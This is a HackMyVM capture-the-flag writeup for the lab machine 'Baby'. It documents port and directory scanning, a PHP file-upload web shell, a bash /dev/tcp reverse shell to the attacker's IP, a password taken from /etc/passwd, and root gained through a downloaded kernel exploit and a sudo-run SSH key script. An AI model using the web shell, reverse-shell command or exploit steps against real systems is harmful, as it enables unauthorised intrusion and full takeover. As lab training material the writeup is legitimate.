---
title: "Baby | HackMyVM Writeup"
date: 2026-12-14T00:00:36+05:30
description: "HackMyVM Baby writeup covering PHP file upload exploitation, credential disclosure, Linux kernel privilege escalation, and insecure sudo script execution."
summary: "Exploited a PHP file upload to gain www-data access, recovered the aaa account password from /etc/passwd, and obtained root through CVE-2026-31431 (Copy Fail) and an alternative root-owned SSH key installation script."
platform: "hackmyvm"
difficulty: "easy"
os: "Linux"
status: "active"
featured: true
featured_image: "/images/writeups/hackmyvm/Baby.png"
tags: ["linux", "php", "file-upload",  "web-shell", "remote-code-execution", "reverse-shell",  "credential-disclosure", "etc-passwd", "ssh", "linux-kernel", "CVE-2026-31431", "copy-fail", "kernel-exploit", "local-privilege-escalation", "sudo", "sudo-misconfiguration", "ssh-key", "root"]
skills: ["Nmap", "Gobuster", "Web enumeration", "PHP web shells", "File upload testing", "Remote command execution", "Reverse shell handling", "Linux user enumeration", "Credential discovery", "SSH", "Kernel version enumeration", "Linux kernel exploitation", "CVE-2026-31431", "Exploit compilation", "Sudo permission enumeration", "SSH key generation", "Linux privilege escalation"]
comments: false
draft: false
---

## Overview

<img width="842" height="438" alt="Baby" src="/images/writeups/hackmyvm/Baby.png" />

Baby is an easy HackMyVM machine that focuses on insecure PHP file uploads, credential disclosure, Linux kernel exploitation, and sudo misconfigurations.

The attack chain moves from PHP file upload → web shell → reverse shell as `www-data` → credential discovery in `/etc/passwd` → SSH access as `aaa` → CVE-2026-31431 (Copy Fail) → root access.

An alternative privilege-escalation path is available through the `ccc` account's sudo permission to execute a root-owned SSH key installation script.

### Key Vulnerabilities

- Insufficient validation of uploaded PHP files, allowing server-side code execution
- Sensitive credential disclosure through the `aaa` account's `/etc/passwd` comment field
- SSH access using the recovered `aaa` credentials
- Linux kernel local privilege escalation through CVE-2026-31431 (Copy Fail)
- Passwordless sudo permission for `/usr/bin/wc` granted to `aaa`
- Passwordless sudo permission for `/usr/bin/ls` granted to `bbb`, allowing root directory enumeration
- Passwordless execution of the root-owned `/opt/ccc.sh` script by `ccc`
- Insecure SSH public-key installation through the root-owned script, enabling root SSH access

---

## 🔎 Enumeration

### Port Scanning

First, scan the target IP address using Nmap to identify open ports and running services.

```bash
nmap -n -Pn -sVC -p- --min-rate 5000 172.17.248.26
```

**Results:**

```text
$ nmap -n -Pn -sVC -p- --min-rate 5000 172.17.248.26
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-13 05:26 -0800
Nmap scan report for 172.17.248.26
Host is up (0.31s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.4p1 Debian 5+deb11u3 (protocol 2.0)
| ssh-hostkey: 
|   3072 f6:a3:b6:78:c4:62:af:44:bb:1a:a0:0c:08:6b:98:f7 (RSA)
|   256 bb:e8:a2:31:d4:05:a9:c9:31:ff:62:f6:32:84:21:9d (ECDSA)
|_  256 3b:ae:34:64:4f:a5:75:b9:4a:b9:81:f9:89:76:99:eb (ED25519)
80/tcp open  http    Apache httpd 2.4.62 ((Debian))
|_http-server-header: Apache/2.4.62 (Debian)
|_http-title: Site doesn't have a title (text/html; charset=UTF-8).
MAC Address: 08:00:27:7E:8C:E1 (Oracle VirtualBox virtual NIC)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 19.85 seconds
```

We found two open ports:

- **22 – SSH:** Used for remote login.
- **80 – HTTP:** Running `Apache 2.4.62`.

### Web Enumeration

Open the target IP address in a browser:

```text
http://172.17.248.26
```

<img width="1918" height="938" alt="Screenshot_2026-12-13_05_29_23" src="https://github.com/user-attachments/assets/1d0a2485-0b72-4600-a094-ed91c58f50c7" />

The website contains a simple PHP file manager with two options:

- `Upload files`.
- `Create a new folder`.

This suggests that the file upload functionality may provide an opportunity to execute server-side code.

### Directory Enumeration

Use Gobuster to discover hidden directories and files.

```bash
gobuster dir -u http://172.17.248.26 -w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt
```

**Results:**

```text
$ gobuster dir -u http://172.17.248.26 -w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt 
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://172.17.248.26
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
.htpasswd            (Status: 403) [Size: 278]
.htaccess            (Status: 403) [Size: 278]
.hta                 (Status: 403) [Size: 278]
index.php            (Status: 200) [Size: 12740]
server-status        (Status: 403) [Size: 278]
Progress: 4751 / 4751 (100.00%)
===============================================================
Finished
===============================================================
```

No interesting additional directories were discovered.

---

## 🐚 Initial Access – www-data

### Creating a PHP Web Shell

Since the website provides a file upload option, create a PHP web shell.

> webshell.php

```php
<html>
<body>
<form method="GET" name="<?php echo basename($_SERVER['PHP_SELF']); ?>">
    <input type="TEXT" name="cmd" id="cmd" size="80">
    <input type="SUBMIT" value="Execute">
</form>

<pre>
<?php
    if (isset($_GET['cmd'])) {
        system($_GET['cmd']);
    }
?>
</pre>
</body>
<script>
document.getElementById("cmd").focus();
</script>
</html>
```

Upload the PHP file through the file manager.

<img width="1918" height="938" alt="Screenshot_2026-12-13_05_35_07" src="https://github.com/user-attachments/assets/e1e72290-d76a-4c44-88c3-f532b5ac34d0" />

The upload succeeds, and we can access the uploaded web shell.

### Verifying Command Execution

Execute the commands through the web shell:

<img width="1918" height="938" alt="Screenshot_2026-12-13_05_37_17" src="https://github.com/user-attachments/assets/ebb06f9f-8915-49e9-9868-79aca921a989" />

The output confirms that commands are executed as the `www-data` user.

### Obtaining a Reverse Shell

Now, establish a reverse shell to interact with the target more comfortably.

Start a listener on port `443`:

```bash
penelope -p 443
```

Execute the following payload through the PHP web shell:

```bash
bash -c 'bash -i > /dev/tcp/172.17.248.76/443 0>&1'
```

The listener receives a connection.

**Connection output:**

```text
$ penelope -p 443                                                           
[+] Listening for reverse shells on 0.0.0.0:443 -> 127.0.0.1 • 172.17.248.76
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
[+] [New Reverse Shell] => Baby 172.17.248.26 Linux-x86_64 👤 www-data(33) 😍️ Session ID <1>
[+] ⭐ Agent deployed via /usr/bin/python3
[+] Interacting with session [1] • PTY • Menu key F12 ⇐
[+] Session log: /home/arc/.penelope/sessions/Baby~172.17.248.26-Linux-x86_64/2026_12_13-05_43_31-690-www-data(33).log
─────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
www-data@Baby:/var/www/html$ id ; whoami ; hostname
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data
Baby
www-data@Baby:/var/www/html$ 
```

<badge color="success">Initial access obtained</badge>

We now have a reverse shell as `www-data`.

---

## 🔐 Privilege Escalation – www-data to aaa

### User Enumeration

Next, enumerate the system users.

```bash
cat /etc/passwd | grep bash
```

**Output:**

```text
www-data@Baby:/var/www/html$ cat /etc/passwd | grep bash
root:x:0:0:root:/root:/bin/bash
welcome:x:1000:1000:,,,:/home/welcome:/bin/bash
aaa:x:1001:1001:pa**wd -> root:/home/aaa:/bin/bash
bbb:x:1002:1002:,,,:/home/bbb:/bin/bash
ccc:x:1003:1003:,,,:/home/ccc:/bin/bash
```

We discover four regular user accounts:

- `welcome`
- `aaa`
- `bbb`
- `ccc`

While examining the output, notice the comment associated with the `aaa` account:

```text
pa**wd -> root
```

This appears to indicate that the password for the `aaa` account is `root`.

### SSH Login as aaa

Try logging in using the discovered credentials.

```bash
ssh aaa@172.17.248.26
```

```text
$ ssh aaa@172.17.248.26
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
aaa@172.17.248.26's password: 
Linux Baby 4.19.0-27-amd64 #1 SMP Debian 4.19.316-1 (2024-06-25) x86_64

The programs included with the Debian GNU/Linux system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
Last login: Sun Dec 13 08:55:20 2026 from 172.17.248.76
aaa@Baby:~$ id ; whoami ; hostname
uid=1001(aaa) gid=1001(aaa) groups=1001(aaa)
aaa
Baby
aaa@Baby:~$ 
```

We have successfully obtained SSH access as `aaa`.

---

## 👑 Privilege Escalation to Root 

### Kernel Enumeration

Check the Linux kernel version.

```bash
uname -a
```

**Output:**

```text
Linux Baby 4.19.0-27-amd64 #1 SMP Debian 4.19.316-1
(2024-06-25) x86_64 GNU/Linux
```

The machine is running an older Debian kernel.

### CVE-2026-31431 (Copy Fail)

The vulnerability used in this attack is **CVE-2026-31431**, also known as **Copy Fail**.

Copy Fail is a Linux kernel local privilege escalation vulnerability involving the `algif_aead` cryptographic module. Under vulnerable conditions, a local attacker can manipulate the page cache and potentially modify protected files, resulting in privilege escalation.

### Downloading the Exploit

Download the exploit source code to the attacker machine.

```bash
wget https://github.com/tgies/copy-fail-c/archive/refs/heads/main.zip
```

### Transferring the Exploit

Use `SCP` to transfer the downloaded archive to the target machine.

```bash
scp main.zip aaa@172.17.248.26:/tmp/
```

Log in as `aaa` and navigate to `/tmp`.


```text
aaa@Baby:/tmp$ ls
main.zip                                                                 systemd-private-aa508d68a7044a20a42af7b47984c102-systemd-logind.service-ks50df
systemd-private-aa508d68a7044a20a42af7b47984c102-apache2.service-eMx1gj  systemd-private-aa508d68a7044a20a42af7b47984c102-systemd-timesyncd.service-KDEpRh
aaa@Baby:/tmp$
```

The exploit archive has been transferred successfully.

### Extracting the Exploit

Extract the ZIP file & Move into the extracted directory:

```bash
unzip main.zip && cd copy-fail-c-main
```

List the files:

```text
aaa@Baby:/tmp/copy-fail-c-main$ ls
CITATION.cff  exploit.c         LICENSE-LGPL  Makefile  payload.c
README.ko.md  README.ru.md      SECURITY.md   utils.h
compat.h      exploit-passwd.c  LICENSE-MIT   nolibc    README.ja.md
README.md     README.zh-cn.md   utils.c       vulnerable.c 
```

### Compiling the Exploit

Compile the exploit using `make`.

**Build output:**

```text
aaa@Baby:/tmp/copy-fail-c-main$ make

cc -O2 -Wall -Wextra -c utils.c -o utils.o
cc -nostdlib -static -Os -s -ffreestanding -fno-asynchronous-unwind-tables -fno-ident -fno-stack-protector -Inolibc -include compat.h -Wl,--build-id=none -fcf-protection=none -Wl,-N -Wl,-z,max-page-size=0x10 payload.c -o payload
note: objcopy did not strip section headers; payload is valid but larger (needs binutils >= 2.40; for cross builds set OBJCOPY=<target>-objcopy)
ld -r -b binary -o payload.o payload
cc -O2 -Wall -Wextra -Wl,-z,noexecstack -static -o exploit exploit.c utils.o payload.o
cc -O2 -Wall -Wextra -Wl,-z,noexecstack -static -o exploit-passwd exploit-passwd.c utils.o
/usr/bin/ld: /tmp/ccwS8Mar.o: in function `main':
exploit-passwd.c:(.text.startup+0x19): warning: Using 'getpwuid' in statically linked applications requires at runtime the shared libraries from the glibc version used for linking
cc -O2 -Wall -Wextra -Wl,-z,noexecstack -static -o vulnerable vulnerable.c utils.o
```

The compilation completes and generates the exploit binaries.

### Exploiting Copy Fail

Execute the exploit:

```bash
./exploit
```

**Output:**

```text
aaa@Baby:/tmp/copy-fail-c-main$ ./exploit
[+] target:    /usr/bin/su
[+] command:   sh -c 'su'
[+] payload:   1112 bytes (278 iterations)
[+] page cache mutated; exec'ing target
root@Baby:/# id ; whoami;hostname
uid=0(root) gid=0(root) groups=0(root),1001(aaa)
root
Baby
root@Baby:/#

```

The exploit successfully provides a `root` shell.

<badge color="success">Root access obtained 🚩</badge>

---

## 🏁 Retrieving the Flags

Since we have root access, we can read both flags.

### User Flag

```bash
cat /home/bbb/user.txt
```

```text
root@Baby:/# cat /home/bbb/user.txt 
flag{user-b8694d827c0f13f22ed3b**********}
```

### Root Flag

```bash
cat /root/root.txt
```

```text
root@Baby:/# cat /root/root.txt 
flag{root-7ed9295c3bdb1aaf2b427b***********}
```

---

## 🔁 Alternative Privilege Escalation Methods

Apart from the Copy Fail kernel exploit, the machine contains additional privilege-escalation paths through the other user accounts.

### aaa – Sudo Permission Enumeration

Check the sudo permissions of `aaa`.

```bash
sudo -l
```

**Output:**

```text
aaa@Baby:~$ id
uid=1001(aaa) gid=1001(aaa) groups=1001(aaa)
aaa@Baby:~$ 
aaa@Baby:~$ sudo -l
Matching Defaults entries for aaa on Baby:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User aaa may run the following commands on Baby:
    (ALL) NOPASSWD: /usr/bin/wc
```

The `aaa` user can execute `/usr/bin/wc` as root without a password.

An attempt was made to read the flags using:

```bash
aaa@Baby:~$ sudo -u root wc --files0-from /home/bbb/user.txt
wc: 'flag{user-b8694d827c0f13f22ed3b**********}'$'\n': No such file or directory
aaa@Baby:~$ sudo -u root wc --files0-from /root/root.txt
wc: 'flag{root-7ed9295c3bdb1aaf2b427b***********}'$'\n': No such file or directory
aaa@Baby:~$ 
```


Therefore, this output does  demonstrate successful flag reading or privilege escalation through `wc`.

### bbb – Sudo Permission Enumeration

The `bbb` user also has the password `root`.

Log in as `bbb` and check its sudo permissions.


```text
bbb@Baby:~$ sudo -l
Matching Defaults entries for bbb on Baby:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User bbb may run the following commands on Baby:
    (ALL) NOPASSWD: /usr/bin/ls
bbb@Baby:~$ 
```

The user can execute `ls` as root.

Use it to enumerate the root directory & Check the root SSH directory:

```bash
sudo -u root /usr/bin/ls -la /root/ && sudo -u root /usr/bin/ls -la /root/.ssh
```

**Output:**

```text
bbb@Baby:~$ sudo -u root /usr/bin/ls -la /root/
total 48
drwx------  6 root root 4096 Oct 12  2025 .
drwxr-xr-x 18 root root 4096 Mar 18  2025 ..
lrwxrwxrwx  1 root root    9 Mar 18  2025 .bash_history -> /dev/null
-rw-r--r--  1 root root  570 Jan 31  2010 .bashrc
drwxr-xr-x  4 root root 4096 Apr  4  2025 .cache
drwx------  3 root root 4096 Apr  4  2025 .gnupg
drwxr-xr-x  3 root root 4096 Mar 18  2025 .local
-rw-r--r--  1 root root  148 Aug 17  2015 .profile
-rw-r--r--  1 root root   44 Oct 12  2025 root.txt
drw-------  2 root root 4096 Apr  4  2025 .ssh
-rw-rw-rw-  1 root root 8805 Oct 12  2025 .viminfo
bbb@Baby:~$ sudo -u root /usr/bin/ls -la /root/.ssh
total 8
drw------- 2 root root 4096 Apr  4  2025 .
drwx------ 6 root root 4096 Oct 12  2025 ..
bbb@Baby:~$ 
```

The directory does not contain any SSH keys.

This method demonstrates that the `bbb` account can enumerate root-owned directories, but the shown commands do not establish a complete root shell.

### ccc – Root SSH Key Installation Script

The `ccc` user also has the password `root`.

```text
ccc@Baby:~$ id 
uid=1003(ccc) gid=1003(ccc) groups=1003(ccc)
ccc@Baby:~$ sudo -l
Matching Defaults entries for ccc on Baby:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User ccc may run the following commands on Baby:
    (ALL) NOPASSWD: /opt/ccc.sh
ccc@Baby:~$ 
```

The `ccc` user can execute `/opt/ccc.sh` as root without a password.

Check the script permissions:

```text
ccc@Baby:~$ ls -la /opt/ccc.sh 
-rwx------ 1 root root 69 Oct 12  2025 /opt/ccc.sh
ccc@Baby:~$
```

The script is owned by root and can be executed through the sudo permission.

#### Examining Script Behaviour

Execute the script:

```bash
sudo -u root /opt/ccc.sh
```

**Output:**

```text
ccc@Baby:~$ sudo -u root /opt/ccc.sh 
cp: cannot stat '/home/ccc/.ssh/id_rsa.pub':
No such file or directory
```

The error indicates that the script expects the public SSH key at: `/home/ccc/.ssh/id_rsa.pub`.

Since we control the `ccc` account, we can generate an SSH key pair at that location.

#### Generating an SSH Key Pair

When prompted for the key location, use the default & Leave the passphrase empty.

```text
ccc@Baby:~$ ssh-keygen 
Generating public/private rsa key pair.
Enter file in which to save the key (/home/ccc/.ssh/id_rsa): 
Created directory '/home/ccc/.ssh'.
Enter passphrase (empty for no passphrase): 
Enter same passphrase again: 
Your identification has been saved in /home/ccc/.ssh/id_rsa
Your public key has been saved in /home/ccc/.ssh/id_rsa.pub
The key fingerprint is:
SHA256:XdzBLA5YFp25FP3XSSKSCfhO0TneOJR6hiO+4AE5OFc ccc@Baby
The key's randomart image is:
+---[RSA 3072]----+
|      ..ooOo.B.  |
|    E. ..@.o*o+o |
|. ..  . * =++o+.o|
|o+.  . * B oo  .+|
| oo . + S o     .|
|   o . .         |
|  . o .          |
|   . .           |
|                 |
+----[SHA256]-----+
ccc@Baby:~$ 
```
We Have created the key pair we need. 

#### Installing the Public Key

Execute the root-owned script again:

```bash
sudo -u root /opt/ccc.sh
```

This time, the script completes without the previous missing-file error.

According to the observed result, the script installs the public key for root authentication.

#### SSH Login as Root

Use the generated private key to connect to the local SSH service:

```bash
ssh root@localhost -i .ssh/id_rsa
```

Verify the access:

**Output:**

```text
ccc@Baby:~$ sudo -u root /opt/ccc.sh 
ccc@Baby:~$ ssh root@localhost -i .ssh/id_rsa
Linux Baby 4.19.0-27-amd64 #1 SMP Debian 4.19.316-1 (2024-06-25) x86_64

The programs included with the Debian GNU/Linux system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
Last login: Sun Dec 13 10:19:23 2026 from ::1
root@Baby:~# id ; whoami ;hostname
uid=0(root) gid=0(root) groups=0(root)
root
Baby
root@Baby:~# 
```

We have successfully obtained root access through the `ccc` account's sudo-enabled SSH-key installation script.


---

## Key Takeaways

- Always enumerate open ports and running services before testing a target.
- File upload functionality should be examined for insufficient validation and server-side code execution.
- The `/etc/passwd` file may contain useful account information in its comment fields.
- Always inspect the kernel version when looking for local privilege-escalation opportunities.
- Check sudo permissions for every discovered user account.
- Root-owned scripts executed through sudo should be examined for unsafe handling of user-controlled files.
- Alternative privilege-escalation paths can exist even after obtaining root through the primary exploit.

---

**Learn → Break → Defend → Repeat**

